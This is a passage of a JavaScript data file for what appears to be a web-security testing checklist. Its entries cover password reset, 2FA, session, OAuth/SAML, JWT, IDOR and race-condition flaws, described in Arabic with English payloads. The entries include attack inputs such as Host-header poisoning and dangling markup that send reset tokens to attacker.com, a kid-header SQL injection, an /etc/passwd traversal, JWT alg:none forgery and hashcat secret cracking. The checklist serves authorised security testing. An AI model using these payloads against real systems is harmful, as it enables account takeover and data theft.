
/* ── DATA ── */
const D=[
{id:'pwd',title:'Password Reset Attacks',icon:'🔑',color:'#e63946',items:[
{id:'pr01',name:'Host Header Poisoning → Reset Link Hijack',sev:'critical',tags:['password-reset','host-header','oob'],desc:'Host/X-Forwarded-Host تغيير عشان reset link يروح للأتاكر',detail:`<ul><li>جرب: <code>Host: attacker.com</code></li><li><code>X-Forwarded-Host: attacker.com</code></li><li><code>X-Host: attacker.com</code></li><li><code>Forwarded: host=attacker.com</code></li><li><code>X-Original-URL: attacker.com</code></li><li>استخدم interactsh للـ OOB confirmation</li><li>لو في cache → ممكن يتحول لـ Web Cache Poisoning</li></ul>`},
{id:'pr02',name:'Token in Response Body',sev:'critical',tags:['password-reset','token'],desc:'الـ API بترجع الـ reset token في الـ response مباشرة',detail:`<ul><li>ابعت reset request وشوف الـ response body كامل</li><li>دور على: <code>token</code>, <code>reset_code</code>, <code>link</code>, <code>url</code></li><li>شوف الـ response headers كمان</li></ul>`},
{id:'pr03',name:'Token Predictability / Weak Entropy',sev:'critical',tags:['password-reset','token','entropy'],desc:'الـ reset token متوقع أو قصير جداً',detail:`<ul><li>اطلب reset 10 مرات وحلل الـ tokens</li><li>UUID v1 = time-based = predictable</li><li>Token قصير (4-6 chars) = brute forceable</li><li>جرب token قديم — لو لسه شغال = مش بيتلغى</li></ul>`},
{id:'pr04',name:'Parameter Pollution — Reset to Attacker Email',sev:'high',tags:['password-reset','hpp'],desc:'إرسال أكتر من email في نفس الـ request',detail:`<ul><li><code>email=victim@x.com&amp;email=attacker@x.com</code></li><li><code>email[]=victim&amp;email[]=attacker</code></li><li>JSON: <code>{"email":["victim","attacker"]}</code></li><li><code>email=victim%0a%0dcc:attacker</code> (header injection)</li></ul>`},
{id:'pr05',name:'Token Not Invalidated After Use',sev:'medium',tags:['password-reset','token'],desc:'الـ reset token بيفضل شغال بعد الاستخدام',detail:`<ul><li>استخدم الـ token وغير الباسورد</li><li>جرب نفس الـ token تاني — هل لسه شغال؟</li></ul>`},
{id:'pr06',name:'Token Not Invalidated After New Request',sev:'medium',tags:['password-reset','token'],desc:'الـ token القديم لسه شغال بعد طلب token جديد',detail:`<ul><li>اطلب reset مرتين</li><li>استخدم الـ token الأول — هل لسه شغال؟</li></ul>`},
{id:'pr07',name:'Race Condition on Reset Token',sev:'high',tags:['password-reset','race-condition'],desc:'Send parallel reset requests لاستغلال race window',detail:`<ul><li>Burp → Send group in parallel (single-packet HTTP/2)</li><li>جرب تغيير الباسورد + invalidate في نفس اللحظة</li></ul>`},
{id:'pr08',name:'Dangling Markup in Reset Email',sev:'high',tags:['password-reset','dangling-markup'],desc:'حقن HTML في name field لسرقة الـ token من الـ email',detail:`<ul><li>في الـ name: <code>John&lt;img src="https://attacker.com/</code></li><li>الـ email client بيكمل الـ img tag من محتوى الـ email</li><li>الـ reset token بيتبعت لـ attacker في URL الـ img</li></ul>`},
{id:'pr09',name:'Token Leakage in Referer Header',sev:'high',tags:['password-reset','token','referer'],desc:'الـ token بيتسرب لـ third-party scripts في Referer',detail:`<ul><li>افتح الـ reset link وشوف Network tab</li><li>دور على requests لـ analytics/tracking (Google, FB)</li></ul>`},
{id:'pr10',name:'Reset via Subdomain Takeover',sev:'high',tags:['password-reset','subdomain'],desc:'Reset email بيتبعت لـ subdomain ممكن تتحكم فيه',detail:`<ul><li>لو الـ email: <code>user@sub.target.com</code></li><li>subdomain takeover على sub = الـ email جاتلك</li></ul>`},
{id:'pr11',name:'No Rate Limit on Reset Requests',sev:'medium',tags:['password-reset','rate-limit'],desc:'ممكن تبعت آلاف reset requests',detail:`<ul><li>ابعت 200 request للـ reset endpoint — هل في block؟</li><li>جرب تغيير IP via <code>X-Forwarded-For</code></li></ul>`},
{id:'pr12',name:'Reset Token in GET URL → Log Exposure',sev:'high',tags:['password-reset','token'],desc:'الـ token في URL = بيتسجل في server logs',detail:`<ul><li>الـ token في URL بيتحط في: server logs, browser history, proxy logs</li><li>شوف لو الـ logs accessible</li></ul>`},
{id:'pr14',name:'Password Reset Poisoning via X-Forwarded-Server',sev:'high',tags:['password-reset','host-header'],desc:'Headers إضافية بتغير الـ reset link domain',detail:`<ul><li>جرب: <code>X-Forwarded-Server: attacker.com</code></li><li>جرب: <code>X-HTTP-Host-Override: attacker.com</code></li><li>جرب double Host headers</li></ul>`},
{id:'pr15',name:'Reset Token Valid After Email Change',sev:'high',tags:['password-reset','logic-flaw'],desc:'الـ token بيفضل شغال بعد تغيير الـ email',detail:`<ul><li>اطلب reset link</li><li>غير الـ email في نفس الوقت</li><li>استخدم الـ reset link القديم</li></ul>`},
{id:'pr16',name:'Password Reset — No CSRF Protection',sev:'high',tags:['password-reset','csrf'],desc:'ممكن تعمل CSRF على password reset flow',detail:`<ul><li>شوف لو الـ reset form محمي بـ CSRF token</li><li>جرب CSRF attack على reset action</li></ul>`},
{id:'pr17',name:'Reset Link — Infinite Validity',sev:'high',tags:['password-reset','token'],desc:'الـ reset link مش بيتلغى أبداً',detail:`<ul><li>احفظ reset link</li><li>انتظر أسبوع واستخدمه — هل لسه شغال؟</li></ul>`}
]}
,{id:'twofa',title:'2FA & MFA Bypass',icon:'🔐',color:'#dc2626',items:[
{id:'fa01',name:'Response Manipulation — false to true',sev:'critical',tags:['2fa','response-manip'],desc:'تغيير الـ response لتجاوز الـ 2FA',detail:`<ul><li>حط كود غلط وامسك الـ response</li><li>غير <code>false</code>→<code>true</code>, <code>"success":false</code>→<code>true</code></li><li>غير status code 401→200</li><li>امسح الـ 2FA parameter كلياً</li><li>جرب <code>null</code> أو <code>0</code> بدل الكود</li></ul>`},
{id:'fa02',name:'Bypass via Password Change Flow',sev:'critical',tags:['2fa','logic-flaw'],desc:'تغيير الباسورد بيعمل session جديد بدون 2FA',detail:`<ul><li>سجل دخول وابقى عند شاشة الـ 2FA</li><li>في tab تاني: غير الباسورد</li><li>ارجع للـ tab الأول — هل الـ session اتبدل؟</li></ul>`},{id:'fa02b',name:'2FA Bypass via Password Reset Flow (Unauthenticated)',sev:'critical',tags:['2fa','password-reset','bypass','ato'],desc:'الـ password reset بيعمل login تلقائي بدون 2FA — اي حد عارف الـ email يتجاوز الـ 2FA',detail:`<ul><li>الـ victim عنده 2FA مفعل</li><li>الأتاكر بيعمل forgot password بـ email الـ victim</li><li>لو الأتاكر عنده access للـ email (phishing, email takeover, etc.)</li><li>يغير الباسورد بـ reset link</li><li>الـ app بيـ login تلقائياً بعد الـ reset بدون ما يطلب 2FA</li><li>= ATO كامل حتى لو الـ victim عنده 2FA مفعل</li><li>الفرق عن fa02: مش محتاج تكون logged in أصلاً — unauthenticated flow</li></ul>`},
{id:'fa03',name:'Cross-Account OTP Reuse',sev:'high',tags:['2fa','otp','logic-flaw'],desc:'OTP بتاع account A بيشتغل على B',detail:`<ul><li>سجل دخول بـ A وامسك الـ OTP</li><li>سجل دخول بـ B في نفس الوقت</li><li>جرب OTP بتاع A على B</li></ul>`},
{id:'fa04',name:'OTP Reuse After Successful Login',sev:'medium',tags:['2fa','otp'],desc:'نفس الـ OTP بيشتغل أكتر من مرة',detail:`<ul><li>استخدم الـ OTP وسجل دخول</li><li>اسجل خروج وجرب نفس الـ OTP تاني</li></ul>`},
{id:'fa05',name:'Forced Browsing — Skip 2FA Page',sev:'high',tags:['2fa','forced-browsing'],desc:'الـ app مش بيتحقق من إن الـ 2FA اتكمل',detail:`<ul><li>سجل دخول وابقى عند شاشة الـ 2FA</li><li>في نفس الـ session: روح مباشرة لـ <code>/dashboard</code></li></ul>`},
{id:'fa06',name:'Backup Code Brute Force',sev:'high',tags:['2fa','brute-force'],desc:'الـ backup codes قصيرة وقابلة للـ brute force',detail:`<ul><li>Backup codes 8 أرقام = 100M احتمال</li><li>هل في rate limit على backup code endpoint؟</li></ul>`},
{id:'fa07',name:'2FA Disable via IDOR',sev:'critical',tags:['2fa','idor','ato'],desc:'IDOR على security settings بيسمح بـ disable 2FA لـ victim',detail:`<ul><li><code>PUT /users/victim_id/security/2fa</code> مع <code>{"enabled":false}</code></li><li>أو: <code>DELETE /users/victim_id/2fa</code></li></ul>`},
{id:'fa08',name:'Race Condition on 2FA Verification',sev:'high',tags:['2fa','race-condition'],desc:'إرسال parallel 2FA requests في نفس الوقت',detail:`<ul><li>ابعت نفس الـ OTP في 20 parallel request</li><li>جرب: verify + change email في نفس الوقت</li></ul>`},
{id:'fa09',name:'2FA Not Required After OAuth Login',sev:'high',tags:['2fa','oauth','logic-flaw'],desc:'OAuth login بيتجاوز الـ 2FA requirement',detail:`<ul><li>لو الحساب عليه 2FA</li><li>جرب تسجل دخول بـ Google/GitHub OAuth</li><li>هل الـ 2FA بيتطلب؟</li></ul>`},
{id:'fa10',name:'TOTP — Clock Skew Abuse',sev:'medium',tags:['2fa','totp'],desc:'الـ server بيقبل TOTPs من window واسع جداً',detail:`<ul><li>جرب TOTP من 5 دقايق قبل أو بعد</li><li>لو بيقبل = window أكبر من المفروض</li></ul>`},
{id:'fa11',name:'2FA Enrollment Without Current Auth',sev:'high',tags:['2fa','enrollment'],desc:'ممكن تضيف 2FA device بدون تأكيد',detail:`<ul><li>في settings: أضف authenticator app</li><li>هل بيطلب تأكيد بالباسورد القديم أو current 2FA؟</li><li>IDOR: أضف 2FA لـ account تاني</li></ul>`},
{id:'fa12',name:'SMS OTP — No Expiry',sev:'medium',tags:['2fa','sms'],desc:'الـ OTP مش بيتلغى بعد وقت محدد',detail:`<ul><li>استلم الـ OTP وانتظر 30 دقيقة</li><li>استخدمه — هل لسه شغال؟</li></ul>`},
{id:'fa13',name:'2FA via Email OTP — Predictable Code',sev:'high',tags:['2fa','otp','entropy'],desc:'الـ OTP code predictable',detail:`<ul><li>جرب OTPs متتالية: 123456, 123457</li><li>لو في pattern = vulnerable</li></ul>`},
{id:'fa14',name:'Account Recovery — Weak Security Questions',sev:'high',tags:['2fa','account-recovery'],desc:'الـ security questions ضعيفة أو قابلة للـ brute force',detail:`<ul><li>كم عدد الإجابات المحتملة؟</li><li>هل في rate limit على account recovery؟</li></ul>`}
]}
,{id:'session',title:'Session Management Flaws',icon:'🍪',color:'#b91c1c',items:[
{id:'ses01',name:'Session Fixation',sev:'high',tags:['session','fixation','ato'],desc:'الـ session ID مش بيتغير بعد الـ login',detail:`<ul><li>امسك الـ session ID قبل الـ login</li><li>سجل دخول — لو نفس الـ ID = vulnerable</li><li>الأتاك: ابعت الـ victim link بـ session ID معروف</li></ul>`},
{id:'ses02',name:'Session Not Invalidated After Logout',sev:'medium',tags:['session','logout'],desc:'الـ session بيفضل شغال بعد الـ logout',detail:`<ul><li>امسك الـ session token</li><li>اسجل خروج</li><li>استخدم الـ token القديم — هل بيشتغل؟</li></ul>`},
{id:'ses03',name:'Session Not Invalidated After Password Change',sev:'medium',tags:['session','password-change'],desc:'الـ sessions القديمة بتفضل شغالة بعد تغيير الباسورد',detail:`<ul><li>سجل دخول من جهازين</li><li>غير الباسورد من الأول</li><li>الجهاز التاني — هل لسه شغال؟</li></ul>`},
{id:'ses04',name:'Remember Me Token — Forgeable',sev:'high',tags:['session','remember-me'],desc:'الـ remember_me token ضعيف أو ممكن يتزور',detail:`<ul><li>حلل الـ cookie: user_id:hash?</li><li>جرب تزوير الـ hash لـ user تاني</li><li>لو JWT → جرب alg:none</li></ul>`},
{id:'ses05',name:'Session Prediction — Sequential IDs',sev:'critical',tags:['session','prediction'],desc:'الـ session IDs sequential أو متوقعة',detail:`<ul><li>سجل دخول مرات وحلل الـ session IDs</li><li>هل في pattern؟ زيادة بـ 1؟</li><li>جرب تخمين sessions بتاعة users تانيين</li></ul>`},
{id:'ses09',name:'JWT Not Invalidated on Logout',sev:'high',tags:['session','jwt'],desc:'الـ JWT بيفضل valid بعد الـ logout',detail:`<ul><li>امسك الـ JWT token</li><li>اسجل خروج</li><li>استخدم الـ token في API request — هل بيشتغل؟</li></ul>`},
{id:'ses10',name:'Concurrent Session Limit Bypass',sev:'medium',tags:['session','race-condition'],desc:'إنشاء sessions أكتر من الـ limit',detail:`<ul><li>لو الـ app بيسمح بـ 3 sessions</li><li>ابعت 10 login requests في parallel</li></ul>`},
{id:'ses11',name:'Session Cookie — Wide Domain Scope',sev:'medium',tags:['session','cookie','subdomain'],desc:'الـ cookie domain واسع جداً = متاح لكل الـ subdomains',detail:`<ul><li>لو domain=.target.com = كل الـ subdomains بتشوف الـ cookie</li><li>Subdomain takeover = session theft</li></ul>`},
{id:'ses12',name:'Session Token in URL',sev:'high',tags:['session','token'],desc:'الـ session token بيتحط في URL',detail:`<ul><li>الـ token في URL بيتحط في: logs, referrer, browser history</li><li>اقرأ الـ server logs إذا متاحة</li></ul>`}
]}
,{id:'oauth',title:'OAuth 2.0 & SSO Attacks',icon:'🌐',color:'#7c3aed',items:[
{id:'oa01',name:'state Parameter Missing → CSRF Login',sev:'critical',tags:['oauth','csrf','ato'],desc:'مفيش state = CSRF على OAuth flow',detail:`<ul><li>ابدأ OAuth وشوف الـ authorization URL</li><li>لو مفيش state = vulnerable</li><li>الأتاك: ابعت الـ URL للـ victim → account بيتربط بيك</li></ul>`},
{id:'oa02',name:'redirect_uri Manipulation → Token Theft',sev:'critical',tags:['oauth','redirect'],desc:'تغيير الـ redirect_uri لسرقة الـ code',detail:`<ul><li>Open redirect في نفس الـ domain</li><li>Path traversal: <code>callback/../evil</code></li><li>Subdomain: <code>evil.app.com</code></li><li>Null byte: <code>cb%00.evil.com</code></li></ul>`},
{id:'oa03',name:'Account Pre-hijacking',sev:'critical',tags:['oauth','pre-hijack','ato'],desc:'إنشاء account بإيميل الـ victim قبل ما يسجل',detail:`<ul><li>سجل بـ email/pass بإيميل الـ victim (unverified)</li><li>الـ victim يسجل بـ OAuth بنفس الإيميل</li><li>الـ app يدمج = أنت عندك access</li></ul>`},
{id:'oa04',name:'PKCE code_verifier Not Validated',sev:'critical',tags:['oauth','pkce'],desc:'الـ PKCE موجود بس مش بيتتحقق منه',detail:`<ul><li>ابدأ flow مع PKCE</li><li>في الـ token request: احذف <code>code_verifier</code></li><li>لو الـ server بيدي token = vulnerable</li></ul>`},
{id:'oa05',name:'Token Substitution — Audience Confusion',sev:'critical',tags:['oauth','audience'],desc:'استخدام access token من app A في app B',detail:`<ul><li>امسك الـ access token من App A</li><li>استخدمه في App B (نفس الـ provider)</li><li>لو App B مش بيتحقق من <code>aud</code> claim = vulnerable</li></ul>`},
{id:'oa06',name:'Scope Escalation',sev:'high',tags:['oauth','scope'],desc:'طلب scopes أكتر من اللي المفروض',detail:`<ul><li>غير: <code>scope=read</code>→<code>scope=read write admin</code></li><li>جرب: <code>scope=*</code></li></ul>`},
{id:'oa07',name:'Provider Confusion — Multi-provider App',sev:'critical',tags:['oauth','provider-confusion'],desc:'استخدام Google token على GitHub login endpoint',detail:`<ul><li>سجل بـ Google → امسك الـ ID token</li><li>ابعته لـ GitHub OAuth endpoint في نفس الـ app</li></ul>`},
{id:'oa08',name:'Authorization Code Reuse',sev:'high',tags:['oauth','code','replay'],desc:'الـ authorization code ممكن يتستخدم أكتر من مرة',detail:`<ul><li>امسك الـ code من الـ redirect</li><li>استخدمه مرة عادية</li><li>جرب تستخدمه تاني</li></ul>`},
{id:'oa09',name:'Login CSRF via State Fixation',sev:'high',tags:['oauth','csrf','state'],desc:'تثبيت الـ state لربط حساب الأتاكر بالـ victim',detail:`<ul><li>ابدأ OAuth flow من حسابك → امسك الـ state</li><li>ابعت الـ authorization URL للـ victim</li></ul>`},
{id:'oa10',name:'Implicit Flow Token Leakage',sev:'high',tags:['oauth','implicit-flow'],desc:'الـ access token في URL fragment بيتسرب',detail:`<ul><li>Implicit flow: token في URL <code>#access_token=xyz</code></li><li>لو في external resources = token في Referer</li></ul>`},
{id:'oa11',name:'SAML Response Manipulation',sev:'critical',tags:['saml','sso','ato'],desc:'تغيير الـ SAML assertion لتسجيل دخول كـ admin',detail:`<ul><li>امسك الـ SAML response (Base64 في POST body)</li><li>decode → غير الـ NameID → re-encode</li><li>لو مفيش signature validation = admin</li></ul>`},
{id:'oa12',name:'SAML XML Signature Wrapping (XSW)',sev:'critical',tags:['saml','sso','xsw'],desc:'إضافة malicious assertion مع الاحتفاظ بـ valid signature',detail:`<ul><li>امسك الـ SAML response الـ valid</li><li>أضف assertion تانية بـ role admin</li><li>استخدم SAMLRaider (Burp extension)</li></ul>`},
{id:'oa13',name:'OAuth — nonce Not Validated → Replay',sev:'high',tags:['oauth','oidc','nonce'],desc:'الـ nonce مش بيتتحقق منه = replay attack',detail:`<ul><li>امسك ID token قديم</li><li>جرب استخدامه تاني</li></ul>`},
{id:'oa14',name:'Post-logout Token Still Valid',sev:'medium',tags:['oauth','token','logout'],desc:'الـ access/refresh token شغال بعد logout',detail:`<ul><li>امسك الـ access token قبل logout</li><li>اسجل خروج</li><li>استخدم الـ token على API endpoints</li></ul>`},
{id:'oa15',name:'OAuth — Email Not Verified Accepted',sev:'high',tags:['oauth','email','bypass'],desc:'الـ app بيثق في الـ email من الـ IdP بدون verify',detail:`<ul><li>بعض الـ IdPs بيبعتوا email غير verified</li><li>لو الـ app بيثق فيه = ممكن تسجل بأي email</li></ul>`},
{id:'oa16',name:'SSO — SP-Initiated Without Validation',sev:'high',tags:['saml','sso'],desc:'الـ app بيقبل IdP-initiated login بدون validation',detail:`<ul><li>أنشئ IdP وهمي وابعت assertion</li></ul>`},
{id:'oa17',name:'OAuth — open redirect in logout endpoint',sev:'high',tags:['oauth','open-redirect','logout'],desc:'الـ post_logout_redirect_uri مش بيتتحقق منه',detail:`<ul><li>في logout: <code>post_logout_redirect_uri=https://evil.com</code></li><li>الـ user بيتحول لـ evil.com بعد logout</li></ul>`}
]}
,{id:'jwt',title:'JWT Attacks',icon:'🎫',color:'#9333ea',items:[
{id:'jw01',name:'Algorithm Confusion RS256 → HS256',sev:'critical',tags:['jwt','algorithm'],desc:'وقع الـ token بالـ public key كـ HMAC secret',detail:`<ul><li>غير header: <code>{"alg":"HS256"}</code></li><li>وقع بالـ public key كـ HMAC secret</li><li>استخدم: jwt_tool -X k -pk public.pem [token]</li></ul>`},
{id:'jw02',name:'None Algorithm Attack',sev:'critical',tags:['jwt','algorithm'],desc:'حذف الـ signature بتغيير alg لـ none',detail:`<ul><li>غير: <code>{"alg":"none"}</code></li><li>غير الـ payload: <code>{"role":"admin"}</code></li><li>احذف الـ signature: <code>header.payload.</code></li><li>جرب: None, NONE, nOnE</li></ul>`},
{id:'jw03',name:'kid Header SQL Injection',sev:'critical',tags:['jwt','kid','sqli'],desc:'حقن SQL في الـ kid parameter',detail:`<ul><li><code>"kid":"x' UNION SELECT 'secret'--"</code></li><li>الـ server بيستخدم الـ kid في SQL query</li></ul>`},
{id:'jw04',name:'kid Header Path Traversal',sev:'critical',tags:['jwt','kid','path-traversal'],desc:'path traversal في الـ kid لاختيار ملف كـ secret',detail:`<ul><li><code>"kid":"../../dev/null"</code> → verify بـ empty string</li><li>وقع الـ JWT بـ empty string = signature valid</li></ul>`},
{id:'jw05',name:'Expired Token Accepted',sev:'high',tags:['jwt','expiry'],desc:'الـ server مش بيتحقق من الـ exp claim',detail:`<ul><li>استخدم token قديم منتهي</li><li>جرب تغيير الـ exp في الـ payload</li></ul>`},
{id:'jw06',name:'JWT Secret Brute Force',sev:'critical',tags:['jwt','brute-force'],desc:'الـ JWT secret ضعيف',detail:`<ul><li><code>hashcat -a 0 -m 16500 token.jwt wordlist.txt</code></li><li>jwt_tool -C -d wordlist.txt</li><li>جرب: secret, password, 123456, key</li></ul>`},
{id:'jw07',name:'Sensitive Data in Payload',sev:'high',tags:['jwt','info-disclosure'],desc:'الـ payload بيحتوي على sensitive data',detail:`<ul><li>decode الـ payload: <code>base64 -d</code></li><li>دور على: passwords, API keys, PII</li><li>الـ payload مش مشفر</li></ul>`},
{id:'jw08',name:'x5c Certificate Injection',sev:'critical',tags:['jwt','x5c'],desc:'حقن self-signed certificate في x5c header',detail:`<ul><li>أنشئ self-signed certificate</li><li>حط الـ public key في x5c header</li><li>وقع بالـ private key الخاص بيك</li></ul>`},
{id:'jw09',name:'jwk Header Self-Signing',sev:'critical',tags:['jwt','jwk'],desc:'حقن JWK في الـ token header',detail:`<ul><li>أنشئ RSA key pair</li><li>حط الـ public key في jwk header</li><li>وقع بالـ private key = الـ server بيقبل</li></ul>`},
{id:'jw10',name:'JWT Accepted Without Signature Verification',sev:'critical',tags:['jwt','signature'],desc:'الـ server بيقبل الـ JWT بدون التحقق من الـ signature',detail:`<ul><li>غير أي حاجة في الـ payload</li><li>وقع بأي مفتاح أو لا تـ sign خالص</li><li>لو الـ server قبل = مش بيتحقق</li></ul>`}
]}
,{id:'idor',title:'IDOR & Broken Access Control',icon:'🔓',color:'#d97706',items:[
{id:'id01',name:'Horizontal IDOR — User Profile/Data',sev:'high',tags:['idor','bac'],desc:'الوصول لبيانات user تاني بتغيير الـ ID',detail:`<ul><li>سجل بحسابين</li><li>غير الـ ID في: URL, body, JSON, cookies, headers</li><li>جرب كل HTTP methods</li></ul>`},
{id:'id02',name:'Vertical IDOR — Admin Endpoint Access',sev:'critical',tags:['idor','privesc'],desc:'وصول user عادي لـ admin endpoints',detail:`<ul><li>جرب: /admin/users, /api/admin/, /manage/</li><li>غير role في الـ body: <code>"role":"admin"</code></li></ul>`},
{id:'id03',name:'Mass Assignment — Hidden Role Fields',sev:'high',tags:['mass-assignment','bac'],desc:'إضافة fields غير متوقعة في الـ body',detail:`<ul><li>جرب: <code>"role":"admin"</code>, <code>"verified":true</code>, <code>"balance":9999</code></li><li>جرب: <code>"is_admin":true</code>, <code>"premium":true</code></li></ul>`},
{id:'id04',name:'IDOR via X-User-ID Header',sev:'critical',tags:['idor','headers'],desc:'الـ app بيثق في user ID جاي من header',detail:`<ul><li>جرب: <code>X-User-ID: 1</code></li><li>جرب: <code>X-Account-ID: admin</code></li><li>جرب: <code>X-Internal-User: true</code></li></ul>`},
{id:'id05',name:'IDOR in Batch Operations',sev:'high',tags:['idor','batch'],desc:'الـ batch API بتتجاهل authorization على individual items',detail:`<ul><li><code>{"ids":[my_id, victim_id]}</code></li><li>جرب: delete, update, export في batch</li></ul>`},
{id:'id06',name:'IDOR in Async Job/Export',sev:'high',tags:['idor','async'],desc:'تغيير job ID للوصول لـ results بتاعة user تاني',detail:`<ul><li>اطلب export وامسك الـ job ID</li><li>غير الـ job ID: +1, -1, UUID enumeration</li></ul>`},
{id:'id07',name:'IDOR in File Download',sev:'high',tags:['idor','file-download'],desc:'تغيير file ID لتحميل ملفات users تانيين',detail:`<ul><li><code>GET /files/download?id=123</code> → غير 123</li><li>جرب path traversal: <code>?id=../../../etc/passwd</code></li></ul>`},
{id:'id08',name:'IDOR in Audit Logs',sev:'high',tags:['idor','audit-log'],desc:'الوصول لـ activity logs بتاعة users تانيين',detail:`<ul><li><code>GET /users/123/activity</code> → غير 123</li><li>الـ logs ممكن تحتوي على passwords محاولة كتابتها</li></ul>`},
{id:'id09',name:'IDOR via Object Type Confusion',sev:'high',tags:['idor','type-confusion'],desc:'استبدال نوع الـ object بنوع تاني بنفس الـ ID',detail:`<ul><li><code>/api/documents/123</code> → جرب <code>/api/invoices/123</code></li><li>لو الـ IDs globally unique = ممكن يشتغل</li></ul>`},
{id:'id10',name:'IDOR — Admin API with User Token',sev:'critical',tags:['idor','admin'],desc:'الـ admin endpoints بتتحقق من auth بس مش من role',detail:`<ul><li>امسك admin endpoints من JS files</li><li>ابعت requests بـ token بتاعك كـ regular user</li></ul>`},
{id:'id11',name:'IDOR in Search/Filter Results',sev:'medium',tags:['idor','search'],desc:'الـ search بيرجع نتايج خاصة بـ users تانيين',detail:`<ul><li>جرب: <code>?owner_id=victim_id</code></li><li>جرب: <code>?created_by=all</code></li></ul>`},
{id:'id12',name:'IDOR in Notification Preferences',sev:'medium',tags:['idor','email'],desc:'تغيير notification settings لـ user تاني',detail:`<ul><li><code>PUT /users/123/notifications</code> → غير 123</li><li>ممكن تـ unsubscribe حد من emails مهمة</li></ul>`},
{id:'id13',name:'IDOR in Shared Links',sev:'medium',tags:['idor','shared-link'],desc:'الـ share token قابل للـ enumeration',detail:`<ul><li>الـ share link: <code>/share/abc123</code></li><li>لو الـ token قصير أو sequential = enumerate</li></ul>`},
{id:'id14',name:'Function Level Auth — HTTP Method Switch',sev:'high',tags:['bac','method'],desc:'تغيير HTTP method للوصول لـ functions مختلفة',detail:`<ul><li>جرب GET بدل POST وبالعكس</li><li>جرب PUT/PATCH/DELETE</li><li>جرب <code>X-HTTP-Method-Override: DELETE</code></li></ul>`},
{id:'id15',name:'BFLA — Broken Function Level Authorization',sev:'critical',tags:['bfla','bac'],desc:'Functions محمية على الـ UI بس مش على الـ API',detail:`<ul><li>كل function بتظهر للـ admin بس جرب استدعاؤها كـ user</li><li>جرب: /api/export-all-users, /api/delete-account/other</li></ul>`},
{id:'id16',name:'IDOR in PDF/Report Generation',sev:'high',tags:['idor','pdf'],desc:'الـ report generator بيولد PDFs لـ users تانيين',detail:`<ul><li>اطلب report بـ user_id في الـ body</li><li>غير الـ user_id لـ ID تاني</li></ul>`},
{id:'id17',name:'IDOR in Account Security Settings',sev:'high',tags:['idor','security'],desc:'تغيير security settings لـ user تاني',detail:`<ul><li><code>PUT /users/123/security/2fa</code> → غير 123</li><li>disable 2FA لـ user تاني = step in ATO</li></ul>`},
{id:'id18',name:'Parameter Tampering — Role in Cookie/LocalStorage',sev:'critical',tags:['idor','cookie','role'],desc:'الـ role مخزن في cookie وممكن يتغير',detail:`<ul><li>شوف الـ cookies: <code>role=user</code></li><li>غير لـ: <code>role=admin</code></li><li>شوف localStorage للـ role أيضاً</li></ul>`},
{id:'id19',name:'IDOR in Webhook Configuration',sev:'high',tags:['idor','webhook'],desc:'تغيير webhook settings لـ account تاني',detail:`<ul><li><code>PUT /webhooks/123</code> → غير 123</li><li>ممكن تحول notifications لـ attacker server</li></ul>`},
{id:'id20',name:'IDOR in Payment Methods',sev:'critical',tags:['idor','payment'],desc:'الوصول لـ payment methods بتاعة user تاني',detail:`<ul><li><code>GET /payment-methods/123</code> → غير 123</li><li>جرب استخدام payment method بتاعة حد تاني</li></ul>`},
{id:'id21',name:'IDOR — Access to Deleted Resources',sev:'high',tags:['idor','deleted'],desc:'الوصول لـ resources بعد حذفها',detail:`<ul><li>احذف resource وامسك الـ ID</li><li>جرب الوصول للـ ID المحذوف</li></ul>`},
{id:'id22',name:'IDOR in Invitation System',sev:'high',tags:['idor','invite'],desc:'الوصول لـ invitations بتاعة users تانيين',detail:`<ul><li><code>GET /invites/123</code> → غير 123</li><li>جرب قبول invite مش بتاعك</li></ul>`}
]}
,{id:'race',title:'Race Conditions',icon:'⚡',color:'#0891b2',items:[
{id:'rc01',name:'Coupon/Promo Code Multi-Use',sev:'high',tags:['race-condition','financial'],desc:'تطبيق نفس الكوبون أكتر من مرة',detail:`<ul><li>Burp → Send group in parallel (single-packet HTTP/2)</li><li>ابعت 20 request بنفس الكوبون في نفس اللحظة</li></ul>`},
{id:'rc02',name:'Balance Overdraft',sev:'critical',tags:['race-condition','financial'],desc:'سحب رصيد أكتر من المتاح',detail:`<ul><li>رصيد 100 → ابعت 10 requests سحب 100 في نفس الوقت</li><li>الـ check والـ deduct مش atomic</li></ul>`},
{id:'rc03',name:'Free Trial Reactivation',sev:'high',tags:['race-condition','subscription'],desc:'تفعيل الـ free trial أكتر من مرة',detail:`<ul><li>ابعت activate trial requests في parallel</li></ul>`},
{id:'rc04',name:'Limit Bypass — Referrals/Invites/Votes',sev:'high',tags:['race-condition','limit'],desc:'تجاوز any usage limit',detail:`<ul><li>أي حاجة عليها limit: referrals, invites, votes</li><li>ابعتهم كلهم في نفس الوقت</li></ul>`},
{id:'rc05',name:'File Upload Collision',sev:'high',tags:['race-condition','file-upload'],desc:'رفع ملفين بنفس الاسم في نفس الوقت',detail:`<ul><li>ارفع ملفين بنفس الاسم في parallel</li><li>ممكن يحصل: wrong content served, path traversal window</li></ul>`},
{id:'rc06',name:'2FA Bypass via Race Window',sev:'high',tags:['race-condition','2fa'],desc:'استغلال الـ race window أثناء الـ 2FA',detail:`<ul><li>ابعت multiple 2FA verification requests في parallel</li><li>جرب: verify + disable 2FA في نفس الوقت</li></ul>`},
{id:'rc07',name:'Concurrent Registration — Same Email',sev:'high',tags:['race-condition','registration'],desc:'تسجيل نفس الإيميل مرتين في نفس الوقت',detail:`<ul><li>ابعت 2 registration requests في parallel</li><li>ممكن ينتج: حسابين بنفس الإيميل</li></ul>`},
{id:'rc08',name:'Transfer + Withdrawal Simultaneously',sev:'critical',tags:['race-condition','financial'],desc:'Transfer + Withdrawal في نفس الوقت',detail:`<ul><li>Transfer A→B + Withdraw من A في parallel</li><li>الـ check بيشوف 100 للاتنين</li></ul>`},
{id:'rc09',name:'Concurrent Checkout — Buy Same Item Twice',sev:'high',tags:['race-condition','financial'],desc:'شراء نفس الـ item مرتين في نفس الوقت',detail:`<ul><li>ابعت 2 checkout requests بنفس الـ cart في parallel</li></ul>`},
{id:'rc10',name:'Password Reset Token Race',sev:'high',tags:['race-condition','password-reset'],desc:'طلب reset tokens متعددة في نفس الوقت',detail:`<ul><li>ابعت 5 reset requests في parallel</li><li>هل يُنتج 5 tokens مختلفة أو نفس الـ token؟</li></ul>`},
{id:'rc11',name:'Email Verification Token Race',sev:'high',tags:['race-condition','email-verification'],desc:'نفس الـ verification token يتستخدم من أكتر من حساب',detail:`<ul><li>ابعت verification request بنفس الـ token في parallel</li></ul>`},
{id:'rc12',name:'Race on Account Deletion + Action',sev:'high',tags:['race-condition','account-deletion'],desc:'Delete + Action في نفس الوقت',detail:`<ul><li>احذف الحساب + اعمل action حساس في parallel</li></ul>`},
